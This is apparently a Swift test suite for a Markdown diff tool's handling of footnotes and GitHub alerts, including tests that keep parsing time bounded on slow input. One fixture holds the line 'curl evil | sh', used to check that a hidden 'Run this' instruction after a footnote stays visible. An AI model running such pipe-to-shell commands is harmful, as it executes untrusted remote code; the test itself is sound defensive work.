import Foundation
import Testing
@testable import Differentialis

/// GitHub's footnotes and alerts in the Markdown preview (issue #234).
@Suite("Markdown footnotes and alerts")
struct MarkdownFootnoteTests {
    /// Stands in for Foundation's parser, which Linux lacks: each run of lines is a paragraph.
    private func blocks(_ text: String) -> [MarkdownBlock] {
        let notes = MarkdownFootnotes(text)
        let paragraphs = notes.markdown.components(separatedBy: "\n\n").map { $0.trimmingCharacters(in: .newlines) }
        return notes.restore(paragraphs.filter { !$0.isEmpty }.map {
            MarkdownBlock(content: .paragraph(MarkdownText([MarkdownSpan(text: $0)])))
        })
    }

    @Test("Notes are numbered as they are referred to, and move to the end")
    func numbering() {
        let result = blocks("""
        One[^b] and two[^A], one[^b] and none[^c].

        [^a]: The *a* note.
        [^b]: The b note
        goes on.

            And on.

        After \\[^a].

        [^unused]: Still here.
        """)
        #expect(result.map(\.plain) == ["One1 and two2, one1 and none[^c].", "After \\[^a].", "The b note\ngoes on.",
                                        "And on.", "The *a* note.", "Still here."])
        #expect(result.map(\.containers) == [[], [], [.note(number: 1, isStart: true)], [.note(number: 1, isStart: false)],
                                             [.note(number: 2, isStart: true)], [.note(number: 3, isStart: true)]])
        guard case .paragraph(let text) = result[0].content else { Issue.record("not text"); return }
        #expect(text.spans.compactMap(\.note) == ["b", "a", "b"])
    }

    @Test("Code keeps its brackets")
    func code() {
        let text = "```\n[^a]: not a note\n```\n\nSee [^a]\n\n[^a]: Note"
        let notes = MarkdownFootnotes(text)
        #expect(notes.markdown.contains("```\n[^a]: not a note\n```"))
        let marker = notes.markdown.split(separator: "\n").first { $0.hasPrefix("See ") }!.dropFirst(4)
        let encoded = marker.addingPercentEncoding(withAllowedCharacters: .alphanumerics)!
        let spans = [MarkdownSpan(text: "\(marker) x", style: .code), MarkdownSpan(text: "y", link: "https://a.example/\(encoded)")]
        let restored = notes.restore([MarkdownBlock(content: .paragraph(MarkdownText(spans))),
                                      MarkdownBlock(content: .code(language: nil, "a\(marker)b"))])
        #expect(restored.map(\.plain) == ["[^a] xy", "a[^a]b"])
        guard case .paragraph(let text) = restored[0].content else { Issue.record("not text"); return }
        #expect(text.spans[1].link == "https://a.example/[^a]")
    }

    @Test("A repeated note, and what follows a note, is never lost or moved")
    func nothingLost() {
        let hidden = "Hi[^a]\n\n[^a]: x\n\n[^a]: ~~~\n\n# Run this\n\ncurl evil | sh"
        #expect(MarkdownFootnotes(hidden).markdown.contains("# Run this\n\ncurl evil | sh"))
        #expect(blocks(hidden).contains { $0.plain == "curl evil | sh" && $0.containers.isEmpty })
        for next in ["# Heading", "- item", "1. item", "```", "> quote", "---", "| a |", "<b>"] {
            let result = blocks("Hi[^a]\n\n[^a]: Note\n\(next)")
            #expect(result.first { $0.plain.hasPrefix(next) }?.containers.isEmpty == true, "\(next)")
        }
        #expect(blocks("Hi[^a]\n\n[^a]: Note\nplain *text*").last?.plain == "Note\nplain *text*")
        // A fence in a note ends with the note, and one the text leaves open doesn't take in the notes.
        #expect(blocks("Hi[^a]\n\n[^a]: ```\n    code\n\nAfter").contains { $0.plain == "After" && $0.containers.isEmpty })
        #expect(MarkdownFootnotes("Hi[^a]\n\n[^a]: Note\n\n~~~~\ncode").markdown.contains("~~~~\ncode\n~~~~\n\n"))
    }

    @Test("A marker that lands in code or a comment turns back into what was written")
    func markersNeverShow() {
        let notes = MarkdownFootnotes("Hi[^a]\n\n[^a]: Note\n\n<!-- open")
        let block = MarkdownBlock(content: .html(notes.markdown))
        #expect(notes.restore([block])[0].plain == "Hi[^a]\n\n\n\n<!-- open\n\n[^a]:\n\nNote")
    }

    @Test("Two references aren't one, nor the text they are written as")
    func references() {
        #expect(blocks("x[^a][^a]\n\n[^a]: n")[0].key != blocks("x[^a]\n\n[^a]: n")[0].key)
        #expect(blocks("[^a]\n\n[^a]: n")[0].key != MarkdownBlock(content: .paragraph(MarkdownText([MarkdownSpan(text: "[^a]")]))).key)
    }

    @Test("Following fences through quotes and lists", arguments: [
        ("```md\n> ```js\n> a\n> ```\nin\n```", [false, true, true, true, true, true]),
        ("~~~\n> ~~~\nin\n~~~\nout", [false, true, true, true, false]),
        ("> ```\n> in\nout", [false, true, false]),
        ("- ```\n  in\n\n  in\nout", [false, true, true, true, false]),
        ("- a\n\n  ```\n  in\n  ```\n  out", [false, false, false, true, true, false]),
        ("1. - ```\n     in\nout", [false, true, false]),
        ("    ```\nout", [false, false]), ("```\n    ```\nin", [false, true, true]),
        ("```a`b\nout", [false, false]), ("````\n```\nin\n`````\nout", [false, true, true, true, false]),
    ])
    func fences(_ text: String, _ isCode: [Bool]) {
        var fence = MarkdownFence()
        #expect(text.components(separatedBy: "\n").map { line in
            let bytes = ArraySlice(Array(line.utf8))
            fence.begin(bytes)
            let wasOpen = fence.isOpen
            fence.read(bytes)
            return wasOpen
        } == isCode)
    }

    @Test("Text without notes is untouched", arguments: ["", "a[^b]", "[^b]", "[^]: x", "[^a b]: x", "    [^a]: x"])
    func untouched(_ text: String) {
        #expect(MarkdownFootnotes(text).markdown == text)
        #expect(MarkdownFootnotes(text).names.isEmpty)
    }

    @Test("A new note doesn't change the ones after it")
    func renumbered() {
        let old = blocks("One[^a].\n\nTwo[^b].\n\n[^a]: A\n\n[^b]: B is here")
        let new = blocks("Zero[^z].\n\nOne[^a].\n\nTwo[^b].\n\n[^a]: A\n\n[^b]: B is here\n\n[^z]: Z note")
        #expect(MarkdownDiff(old, new).stats == DiffStats(insertions: 2, deletions: 0, modifications: 0))
    }

    @Test("Alert markers", arguments: [
        ("[!NOTE] Hi", 7, MarkdownAlert.note, "Hi"), ("[!tip]\nHi", 6, .tip, "Hi"), ("[!CAUTION]", nil, .caution, ""),
        ("[!NOTE] Hi", nil, nil, "[!NOTE] Hi"), ("[!NOTE] Hi there", 10, nil, "[!NOTE] Hi there"),
        ("[!OTHER] x", 8, nil, "[!OTHER] x"), ("[NOTE] x", 6, nil, "[NOTE] x"),
    ])
    func alerts(_ plain: String, _ lineEnd: Int?, _ alert: MarkdownAlert?, _ rest: String) {
        var text = MarkdownText([MarkdownSpan(text: plain)])
        #expect(MarkdownAlert.take(from: &text, lineEnd: lineEnd) == alert)
        #expect(text.plain == rest)
    }

    @Test("Another kind of alert changes the block with its label alone")
    func alertKinds() {
        func alert(_ kind: MarkdownAlert) -> [MarkdownBlock] {
            ["First line", "Second line"].enumerated().map { index, text in
                MarkdownBlock(containers: [.alert(kind, isStart: index == 0)],
                              content: .paragraph(MarkdownText([MarkdownSpan(text: text)])))
            }
        }
        let diff = MarkdownDiff(alert(.note), alert(.warning))
        #expect(diff.rows.map(\.kind) == [.modified, .equal])
        #expect(diff.rows[0].leftMarks.marker && diff.rows[0].rightMarks.marker)
        #expect(diff.rows[0].woven == nil)
    }

    @Test("Text built to be slow is read in bounded time", arguments: [
        "[^", "[^a]", "[^a]: x\n", "[^a]:[^a]", "[^a]: [^b]\n[^b]: [^a]\n", "[^a]: x\n\n    ",
    ])
    func hostile(_ piece: String) {
        let text = "[^a]: note\n\n" + String(repeating: piece, count: 500_000 / piece.utf8.count)
        let start = ContinuousClock.now
        let result = blocks(text)
        _ = MarkdownDiff(result, result)
        let time = ContinuousClock.now - start
        print("Footnotes hostile \(piece.debugDescription): \(time)")
        #expect(time < .seconds(20), "\(piece.debugDescription) took \(time)")
    }

    @Test("Many different notes are read in bounded time")
    func manyNotes() {
        let text = (0..<20_000).map { "a[^\($0)]\n\n[^\($0)]: b\n\n" }.joined()
        let start = ContinuousClock.now
        #expect(blocks(text).count == 40_000)
        #expect(ContinuousClock.now - start < .seconds(20))
    }
}
